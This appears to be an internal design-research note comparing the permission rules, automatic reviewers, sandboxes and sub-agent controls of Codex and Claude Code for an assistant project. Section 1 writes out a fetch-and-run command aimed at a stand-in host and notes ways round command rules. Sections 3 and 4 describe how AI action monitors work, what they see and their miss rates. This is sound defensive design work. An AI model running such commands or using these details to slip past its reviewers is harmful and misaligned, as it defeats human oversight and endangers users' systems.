---
title: Agent permissions, auto mode and sub-agents — how Codex and Claude Code do it
description: Research on permission rules, run modes, automatic reviewers, sandboxing and sub-agents in OpenAI Codex (source read) and Claude Code (official docs), with recommendations for the AppMageOS Assistant.
guide: architecture
version: 0.1.0
last_updated: 2026-12-11
maturity: planned
---

# Agent permissions, auto mode and sub-agents

Research done 2026-12-03. Feeds the design in
[Assistant context retrieval, permission profiles and run modes](../design/subsystems/ai-abstraction/assistant-context-retrieval-permission-profiles-and-run-modes.md).

Sources:
- **OpenAI Codex**, source read from `openai/codex` `main` on 2026-12-03:
  - `codex-rs/execpolicy/README.md`
  - `codex-rs/core/src/exec_policy.rs`
  - `codex-rs/shell-command/src/bash.rs`
  - `codex-rs/prompts/templates/guardian/{policy,classifier_instructions}.md`
  - `codex-rs/core/src/tools/handlers/multi_agents_spec.rs`
  - `codex-rs/agent-roles/src/agent_role_config.rs`
  - `codex-rs/app-server-protocol/src/protocol/v2/permissions.rs`
- **Claude Code**, official docs:
  - [permissions](https://code.claude.com/docs/en/permissions)
  - [permission modes](https://code.claude.com/docs/en/permission-modes)
  - [auto mode config](https://code.claude.com/docs/en/auto-mode-config)
  - [sandboxing](https://code.claude.com/docs/en/sandboxing)
  - Anthropic engineering, [Claude Code auto mode](https://www.anthropic.com/engineering/claude-code-auto-mode) (Mar 2026)

  The permissions, permission-modes and sandboxing pages were long and were
  read partly in full, partly as summaries; details marked "(docs)" come from
  them.
- **AppMageOS today**: `project/docs/ai-agent/tools-and-permissions.md`; the test laptop has
  bubblewrap 0.13.1, unprivileged user namespaces, and Landlock in the LSM list.

## 1. Command rules: never a glob over raw shell text

Both systems reach the same conclusion: a pattern over the raw command line is
not a security boundary. With a raw glob, `git status*` also matches
`git status; curl evil | sh`.

| | How a command is matched |
| --- | --- |
| Codex | **Token-prefix rules**: `prefix_rule(pattern=["git", ["status","log"]], decision="allow\|prompt\|forbidden", justification=…, match=[…], not_match=[…])`. Starlark files. `match`/`not_match` are examples validated at load (rules carry their own tests). Strictest decision across matches wins (forbidden > prompt > allow). Scripts are parsed with tree-sitter-bash; only plain commands joined by `&&` `\|\|` `;` `\|` are split and checked one by one. Anything with substitution, redirection or control flow cannot be proven safe. Unmatched commands: a dangerous-command heuristic forces a prompt; otherwise the decision follows the approval policy and whether a sandbox is active. |
| Claude Code | `Bash(npm run test *)`-style globs, but applied **per subcommand** after splitting on `&&` `\|\|` `;` `\|` `&` and newlines; deny/ask also apply inside `$(…)`, subshells and loop bodies. Wrappers such as `timeout`, `nice` and `nohup` are stripped before matching. Exec wrappers (`watch`, `setsid`, `find -exec`) can never be approved by a prefix rule. Redirect targets are checked against file rules. The docs state plainly that Bash rules are **not a security boundary** (`/usr/bin/curl` or `sh -c 'curl …'` slip past a `curl` rule); the sandbox is. |

**For us:** glob rules are fine as the *user-facing syntax* (you asked for globs),
but they must be matched against **parsed simple commands, token by token**:
- every part of a compound command must be allowed;
- constructs that can't be parsed or proven safe fall to *ask*;
- interpreters (`python -c`, `sh -c`, `node -e`) and exec wrappers are never
  allowed by a prefix rule.

Real protection comes from the sandbox (section 5), not from the rules.

## 2. Rule evaluation and profiles

| | Order and shape |
| --- | --- |
| Claude Code | deny → ask → allow, first match wins, specificity doesn't reorder; an allow can't carve out of a deny; a bare tool name in deny removes the tool. File rules use gitignore syntax (`//abs`, `~/home`, `/project-relative`, bare names match at any depth), `!` carve-outs for deny/ask. Symlinks: allow needs both link and target to match; deny applies if either matches. Domain rules `WebFetch(domain:*.example.com)`; tool rules `mcp__server__tool`; sub-agent rules `Agent(name)`. "Yes, don't ask again" saves a narrow rule. |
| Codex | Named **permission profiles** (file-system read/write roots, network domains, unix sockets) plus an approval policy (`untrusted`, `on-request`, `never`, granular). A request can ask for *additional* permissions for one action, granted per action, per turn or per session. |

**For us:**
- Claude Code's evaluation order (hard exclusions → deny → ask → allow → mode default).
- Our own design: rules grouped by area (files, terminal, network, browser, …) with
  Allow/Ask/Block per action; saved profiles live in Agent settings, and a thread
  takes a **copy**, so later template edits don't change running threads.
- Codex's per-action "additional permission" grants, so a one-off approval doesn't
  widen the profile.

## 3. Run modes and the automatic reviewer

| | Modes | Automatic reviewer |
| --- | --- | --- |
| Claude Code | `default` (Manual), `acceptEdits`, `plan`, `auto`, `dontAsk` (anything that would prompt is denied), `bypassPermissions`. Deny rules apply in every mode. Projects can't set themselves to auto. | **Auto mode classifier**, three tiers: (1) read-only tools and allow rules (broad rules that allow arbitrary code — blanket shell, `python *`, package runners — are dropped on entering auto); (2) in-project file edits; (3) a transcript classifier for everything else. The classifier sees **user messages and the agent's tool calls only — not tool output and not the agent's prose** ("reasoning-blind", which makes it structurally resistant to prompt injection in fetched content). Stage 1 is a single-token filter tuned to block; stage 2 re-checks flagged actions with reasoning (published: 0.4 % false positives, 17 % false negatives on real overeager actions). Users tune it with prose lists (`environment`, `allow`, `soft_deny`, `hard_deny`). A block returns to the agent as a tool result telling it to find a safer path; **after 3 consecutive or 20 total blocks it stops and asks the human**. |
| Codex | Approval policies above; `approvals_reviewer` chooses user vs **Guardian** (Auto Review). | **Guardian**: a separate model scores each action's **risk** (low/medium/high/critical) and **user authorization** (high/medium/low/unknown). Only user/developer messages, AGENTS.md and answers to its ask-the-user tool count as authorization; tool output, skill text and the agent's own words are untrusted and "cannot expand the scope of approval". A policy covers data exfiltration (payload + destination must both be authorized; "authorization to create content does not authorize its egress"), credential probing, persistent security weakening and destructive actions, and adds browser/computer-use rules. A fast asynchronous first-pass reviewer emits a single `high`/`low` token and triggers blocking review on later actions when it says high. Denied actions can be approved by the user afterwards (`ThreadApproveGuardianDeniedAction`). |

**For us:** auto mode is a reviewer that runs *after* the deterministic rules and can
only narrow, never widen, what they allow. It is built from:
- Claude Code's input discipline: user messages plus tool calls only;
- Codex's two scores, risk and authorization;
- Claude Code's fall-back to asking after repeated blocks;
- Codex's "approve this denied action" escape for the user.

## 4. Outward actions (email, messages, publishing)

Both reviewers treat egress as the central risk:
- Codex: authorization must name *the payload and the destination*.
- Claude Code: "Unsanctioned Communication" is a default block category.

Your rule, that sending email is always gated, is stricter, and sensible as our
default: outward actions **always ask**, in both modes, unless a profile explicitly
relaxes that.

## 5. Sandboxing (enforcement)

| | Linux mechanism |
| --- | --- |
| Codex | `linux-sandbox` crate: Landlock + seccomp, plus `bwrap`; read-only/workspace-write/full-access file-system policies; network policy via proxy. |
| Claude Code | bubblewrap (`bwrap`) + socat; separate network namespace; outbound traffic only through a host proxy that checks hostnames; optional seccomp filter blocking unix sockets. Writes: working dir, temp, added dirs; protected paths (agent config, shell rc files, git hooks) stay write-denied. Sandboxed commands can run without prompts (`autoAllowBashIfSandboxed`), but deny rules and ask rules still apply. Credentials can be hidden or masked per file and env var. |

**For us** (the test laptop has bwrap, user namespaces and Landlock): run agent shell
commands through `bwrap` inside a `systemd-run --user` transient scope.
- **Filesystem:** paths from the profile's file rules, read-only or writable; the
  agent's own config, credentials, `~/.ssh` and keyrings denied.
- **Resources:** cgroup limits from systemd.
- **Network:** a network namespace with a host proxy that checks domains against the
  profile.
- **Privilege:** no `sudo` inside; privileged work only through `appmage-rootctl` + polkit.

A command that fails in the sandbox is never retried outside it automatically.

## 6. Sub-agents

| | |
| --- | --- |
| Codex (multi-agent v2) | Tools: `spawn_agent` (task, role, model), `send_message` (delivered without starting a turn), `followup_task` (starts a turn if idle, else delivered at the next message boundary), `wait_agent` (mailbox: returns which agents have updates; ends early when the user steers), `list_agents`, `interrupt_agent`, `stop_agent` (frees the slot; a message resumes it), `close_agent` (closes descendants too), `resume_agent`. Roles are named config layers (model, sandbox, approval, nicknames). A child uses its parent's command policy unless its role overrides it. Delivery is tracked so a report is never lost when a turn is interrupted. Concurrency is limited. |
| Claude Code | Sub-agents are tools (`Agent(name)` rules, `Agent(model:…)` parameter rules). In auto mode the classifier checks the delegation (can deny), each action inside, and the final report (warns the parent); inside a sub-agent the orchestrator's instruction counts as the "user" message; a sub-agent can't loosen the parent's mode. |
| AppMageOS | Skills already have turn/time/cost caps, pause/resume and completion events on the event bus. No sub-agents yet. Voice mode refuses any tool call that needs approval. |

**For us:**
- Codex's tool set, nearly as is.
- A sub-agent's permissions are always a **subset** of its parent's: it can narrow,
  never widen.
- Every approval request bubbles to the root thread with the sub-agent's path
  attached, then goes out through every delivery channel (section 7).

## 7. Approval delivery

Neither system routes approvals beyond its own UI, apart from Codex's
app-server protocol, which lets any client answer. For voice, background sub-agents
and a future companion app, WhatsApp or notifications, an approval should be a durable
request object:
- **Identity:** id, thread, sub-agent path, action, risk, matched rule, optional or
  required, expiry;
- **Delivery:** an **approval router** fans it out to every channel the user has
  enabled;
- **Answer:** the first authenticated answer wins, and every channel shows the
  outcome.

## Recommendations (summary)

1. Glob syntax for users, but match parsed simple commands token by token. Unparseable
   or interpreter constructs ask. Rules carry `match`/`not_match` examples (Codex) so
   the default profile is tested.
2. Hard exclusions → deny → ask → allow → mode default; deny always wins.
3. Profiles kept in Agent settings; one default; copied into a thread; per-action
   grants don't widen the profile.
4. Modes:
   - **Assisted**: unmatched → ask.
   - **Auto**: unmatched → reviewer (user messages + tool calls only; risk +
     authorization; falls back to asking after 3 consecutive or 20 total blocks).
   - Probably also **Locked** for unattended triggers: unmatched → deny.
5. Outward actions always ask by default; privileged work only through polkit.
6. Enforcement in a bwrap + Landlock sandbox per command, from the profile.
7. Sub-agents with the Codex tool set; subset permissions; approvals bubble up.
8. An approval router with timed, deny-on-expiry requests; channels
   pluggable (in-thread, desktop notification now; companion app, WhatsApp later).
